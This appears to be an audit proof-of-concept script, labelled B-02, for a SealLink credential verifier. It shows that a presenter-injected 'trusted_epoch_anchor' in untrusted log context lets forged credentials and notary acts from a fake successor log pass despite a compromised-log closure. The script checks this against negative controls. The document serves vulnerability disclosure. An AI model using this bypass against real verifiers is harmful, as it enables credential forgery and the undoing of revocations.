#!/usr/bin/env python3
"""PoC B-02 (BLOCKER): Untrusted Presenter-Supplied `log_ctx["trusted_epoch_anchor"]`
Accepted as Local Policy Trust Anchor in `_verify_log_tracked_item`.

Target: SealLink v1.0.0-draft.19 @ fe8cc226fa1f4105bb15206e7299936c70227b0c
Locations:
  - tools/seallink_verifier.py:10072 (`_verify_log_tracked_item`)
  - tools/seallink_verifier.py:8912, 8988-9013 (`verify_log_checkpoint`)
  - Reachable via `verify_credential`, `verify_notary_act`, `verify_release`, and `verify_invocation` (`L13389`)

Exit 0 iff BOTH the exploit reproduces AND negative controls hold.
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

import _audit_helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def main() -> int:
    ch = H.make_base_chain(tip_height=200)
    k_iss_o = H.make_kp("iss-owner")
    k_iss_cred = H.make_kp("iss-cred")
    k_iss_notary = H.make_kp("iss-notary")
    k_seal = H.make_kp("log-seal")
    k_sub_o = H.make_kp("sub-owner")

    iss_name_pin = H.register_name(
        ch,
        "id/rogue-ca",
        k_iss_o,
        {"link": {"cred": k_iss_cred["xonly"], "notary": k_iss_notary["xonly"]}},
        height=20,
    )
    sub_pin = H.register_name(ch, "id/alice", k_sub_o, {}, height=25)
    iss_cred_pin = H.make_role_issuer_pin(iss_name_pin, k_iss_cred)
    iss_not_pin = H.make_role_issuer_pin(iss_name_pin, k_iss_notary)

    # Real log L_0 (pinned by verifier as expected_log_id = L_0), which was ALREADY permanently closed as LOG_COMPROMISED
    # (and had revoked credentials in its real denials_root)!
    l0_gen_op = {"txid": H.h32("l0-real-gen"), "vout": 0}
    l0_log_id = sl.compute_log_id(H.NETWORK, H.GENESIS, "cred", iss_name_pin["name"], iss_name_pin["registration"], l0_gen_op)

    # Verifier's FencedJournal ALREADY has a permanent LOG_COMPROMISED closure for L_0!
    j = H.new_journal("b02-cred")
    j.record_closure(
        {"log_id": l0_log_id, "role": "cred", "subject_kind": "log"},
        "LOG_COMPROMISED",
        observed_at=H.BASE_TIME + 100 * 600,
        observed_height=100,
    )
    assert j.lookup_closure({"log_id": l0_log_id, "role": "cred", "subject_kind": "log"}) is not None

    # Rogue log operator (holding link.cred key) creates a completely unchained fake successor log L_fake:
    # - Claims predecessor_log_id = L_0 (so expected_log_id == L_0 passes!)
    # - Claims predecessor_terminal_denials_root = SMT_EMPTY_ROOT (erasing ALL revocations in L_0!)
    # - Uses a totally arbitrary genesis_seal_outpoint (NEVER spends L_0's terminal handover seal!)
    # - Uses seq = 2 with a random unrelated prev_log_outpoint (ZERO 0x14 UTXO spine!)
    fake_gen_op = {"txid": H.h32("never-existed-gen"), "vout": 7}
    fake_prev_txid = H.h32("unrelated-dust-tx")
    H.add_confirmed_tx(
        ch,
        fake_prev_txid,
        height=60,
        inputs=[H.make_p2wpkh_input(H.h32("dust-fund"), 0, k_seal, "df")],
        outputs={"0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000}},
    )
    fake_prev_op = {"txid": fake_prev_txid, "vout": 0}

    l_fake_id = sl.compute_log_id(
        H.NETWORK,
        H.GENESIS,
        "cred",
        iss_name_pin["name"],
        iss_name_pin["registration"],
        fake_gen_op,
        predecessor_log_id=l0_log_id,
        predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )

    cred_payload = {
        "type": "seallink-credential/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "issuer": iss_cred_pin,
        "subject": {"mode": "name", "name_pin": sub_pin},
        "credential_kind": "example.org/kyc-v1",
        "claims": {"verified": True},
        "lifecycle": "log_tracked",
        "log_id": l_fake_id,
        "not_before_height": 60,
        "not_after_height": 500,
    }
    cred_env = H.sign_bip340_env(cred_payload, k_iss_cred)
    leaf_d = sl.log_entry_digest(0x01, sl.content_addr(cred_env))
    batch_root, proofs_by_d = sl.build_merkle_tree([leaf_d])
    batch_proof = proofs_by_d[leaf_d]

    cp_fake_payload = {
        "type": "seallink-log-checkpoint/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "role": "cred",
        "issuer": iss_cred_pin,
        "log_id": l_fake_id,
        "genesis_seal_outpoint": fake_gen_op,
        "predecessor_log_id": l0_log_id,
        "seq": 2,
        "prev_checkpoint_id": "22" * 32,  # fabricated!
        "prev_log_outpoint": fake_prev_op,  # NOT even vout=1, NOT a 0x14 tx!
        "terminal": False,
        "next_log_vout": 1,
        "next_log_policy": k_seal["owner_pol"],
        "batch_count": 1,
        "cumulative_entries_count": 1,
        "batch_root": batch_root,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": "33" * 32,  # fabricated!
    }
    cp_fake_env = H.sign_bip340_env(cp_fake_payload, k_iss_cred)
    cp_fake_txid = H.h32("fake-cp2-tx")
    op14_fake = sl.encode_opreturn(0x14, sl.content_addr(cp_fake_env)).hex()
    H.add_confirmed_tx(
        ch,
        cp_fake_txid,
        height=70,
        inputs=[H.make_p2wpkh_input(fake_prev_txid, 0, k_seal, "fcp2")],
        outputs={
            "0": {"script_pubkey_hex": op14_fake, "value_sat": 0},
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14_fake,
    )
    ch["txs"][fake_prev_txid]["outputs"]["0"]["spent_by_txid"] = cp_fake_txid

    cred_id = sl.object_id(cred_payload)
    smt_proof = sl.smt_prove({}, f"cred:{cred_id}|*")

    # Presenter self-authors a fake TrustedEpochAnchor inside UNTRUSTED log_ctx!
    injected_anchor = {
        "log_id": l_fake_id,
        "issuer_name": iss_name_pin["name"],
        "issuer_registration": iss_name_pin["registration"],
        "genesis_seal_outpoint": fake_gen_op,
        "checkpoint_state_id": sl.checkpoint_state_id(cp_fake_payload),
        "checkpoint_txid": cp_fake_txid,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "predecessor_log_id": l0_log_id,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
    }

    log_ctx_clean = {
        "checkpoint": cp_fake_env,
        "checkpoint_txid": cp_fake_txid,
        "batch_proof": batch_proof,
        "smt_proof": smt_proof,
    }
    log_ctx_exploit = {
        **log_ctx_clean,
        "trusted_epoch_anchor": injected_anchor,
    }

    v = H.new_verifier()

    # 1. NEGATIVE CONTROL: Without presenter-injected trusted_epoch_anchor, verifier REFUSES LOG_COMPROMISED!
    r_ctrl = v.verify_credential(
        cred_env,
        None,
        sv.ChainView(ch),
        journal=j,
        log_ctx=log_ctx_clean,
        expected_log_id=l0_log_id,
        trusted_epoch_anchor=None,
    )
    print(f"[CONTROL] clean log_ctx (expected_log_id=L0, L0 closed) -> verdict={r_ctrl.verdict}, code={r_ctrl.refusal_code}")
    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "LOG_COMPROMISED"

    # 2. EXPLOIT A: Injecting trusted_epoch_anchor inside untrusted log_ctx BYPASSES:
    #    - L_0 LOG_COMPROMISED closure in journal
    #    - L_0 predecessor handover chain & denials_root inheritance
    #    - 0x14 UTXO spine (seq=2 spends unrelated vout=0, never chained to genesis!)
    #    - expected_log_id = L_0 shadow-log pinning!
    r_exp = v.verify_credential(
        cred_env,
        None,
        sv.ChainView(ch),
        journal=j,
        log_ctx=log_ctx_exploit,
        expected_log_id=l0_log_id,
        trusted_epoch_anchor=None,
    )
    print(f"[EXPLOIT] log_ctx['trusted_epoch_anchor'] (verify_credential) -> verdict={r_exp.verdict}, details={r_exp.details}")
    assert r_exp.verdict == "ADMIT", f"Expected exploit ADMIT, got {r_exp}"

    # 3. EXPLOIT B: Also reproduce via verify_notary_act (same path called by verify_invocation L13389 with untrusted bundle['notary_log_ctx']!)
    l0_not_id = sl.compute_log_id(H.NETWORK, H.GENESIS, "notary", iss_name_pin["name"], iss_name_pin["registration"], l0_gen_op)
    j_not = H.new_journal("b02-notary")
    j_not.record_closure(
        {"log_id": l0_not_id, "role": "notary", "subject_kind": "log"},
        "LOG_COMPROMISED",
        observed_at=H.BASE_TIME + 100 * 600,
        observed_height=100,
    )
    l_fake_not_id = sl.compute_log_id(
        H.NETWORK,
        H.GENESIS,
        "notary",
        iss_name_pin["name"],
        iss_name_pin["registration"],
        fake_gen_op,
        predecessor_log_id=l0_not_id,
        predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    not_payload = {
        "type": "seallink-notary/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "notary": iss_not_pin,
        "act_kind": "child-within-parent",
        "target_sha256": H.h32("child-grant"),
        "details": {"parent_grant_id": H.h32("parent-grant"), "child_grant_id": H.h32("child-grant"), "ordinal": 1},
        "lifecycle": "log_tracked",
        "log_id": l_fake_not_id,
        "issued_at": H.BASE_TIME + 70 * 600,
    }
    not_env = H.sign_bip340_env(not_payload, k_iss_notary)
    n_leaf = sl.log_entry_digest(0x01, sl.content_addr(not_env))
    n_broot, n_proofs = sl.build_merkle_tree([n_leaf])
    n_bproof = n_proofs[n_leaf]
    cp_not_payload = {
        **cp_fake_payload,
        "role": "notary",
        "issuer": iss_not_pin,
        "log_id": l_fake_not_id,
        "predecessor_log_id": l0_not_id,
        "batch_root": n_broot,
    }
    cp_not_env = H.sign_bip340_env(cp_not_payload, k_iss_notary)
    cp_not_txid = H.h32("fake-not-cp2-tx")
    fake_prev_not = H.h32("unrelated-dust-not")
    H.add_confirmed_tx(
        ch,
        fake_prev_not,
        height=61,
        inputs=[H.make_p2wpkh_input(H.h32("dust-fund-not"), 0, k_seal, "dfn")],
        outputs={"0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000}},
    )
    cp_not_payload["prev_log_outpoint"] = {"txid": fake_prev_not, "vout": 0}
    cp_not_env = H.sign_bip340_env(cp_not_payload, k_iss_notary)
    op14_not = sl.encode_opreturn(0x14, sl.content_addr(cp_not_env)).hex()
    H.add_confirmed_tx(
        ch,
        cp_not_txid,
        height=71,
        inputs=[H.make_p2wpkh_input(fake_prev_not, 0, k_seal, "fncp2")],
        outputs={
            "0": {"script_pubkey_hex": op14_not, "value_sat": 0},
            "1": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14_not,
    )
    ch["txs"][fake_prev_not]["outputs"]["0"]["spent_by_txid"] = cp_not_txid

    n_act_id = sl.object_id(not_payload)
    n_smt = sl.smt_prove({}, f"act:{n_act_id}|*")
    not_log_ctx_clean = {"checkpoint": cp_not_env, "checkpoint_txid": cp_not_txid, "batch_proof": n_bproof, "smt_proof": n_smt}
    not_log_ctx_exploit = {
        **not_log_ctx_clean,
        "trusted_epoch_anchor": {
            "log_id": l_fake_not_id,
            "issuer_name": iss_name_pin["name"],
            "issuer_registration": iss_name_pin["registration"],
            "genesis_seal_outpoint": fake_gen_op,
            "checkpoint_state_id": sl.checkpoint_state_id(cp_not_payload),
            "checkpoint_txid": cp_not_txid,
            "denials_root": sl.SMT_EMPTY_ROOT,
            "predecessor_log_id": l0_not_id,
            "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        },
    }
    r_not_ctrl = v.verify_notary_act(not_env, None, sv.ChainView(ch), journal=j_not, log_ctx=not_log_ctx_clean, expected_log_id=l0_not_id)
    r_not_exp = v.verify_notary_act(not_env, None, sv.ChainView(ch), journal=j_not, log_ctx=not_log_ctx_exploit, expected_log_id=l0_not_id)
    print(f"[CONTROL] clean notary log_ctx -> verdict={r_not_ctrl.verdict}, code={r_not_ctrl.refusal_code}")
    print(f"[EXPLOIT] injected notary log_ctx['trusted_epoch_anchor'] -> verdict={r_not_exp.verdict}")
    assert r_not_ctrl.verdict == "REFUSE" and r_not_ctrl.refusal_code == "LOG_COMPROMISED"
    assert r_not_exp.verdict == "ADMIT"

    print("PASS: PoC B-02 reproduced untrusted log_ctx['trusted_epoch_anchor'] full 0x14 bypass + negative controls verified.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
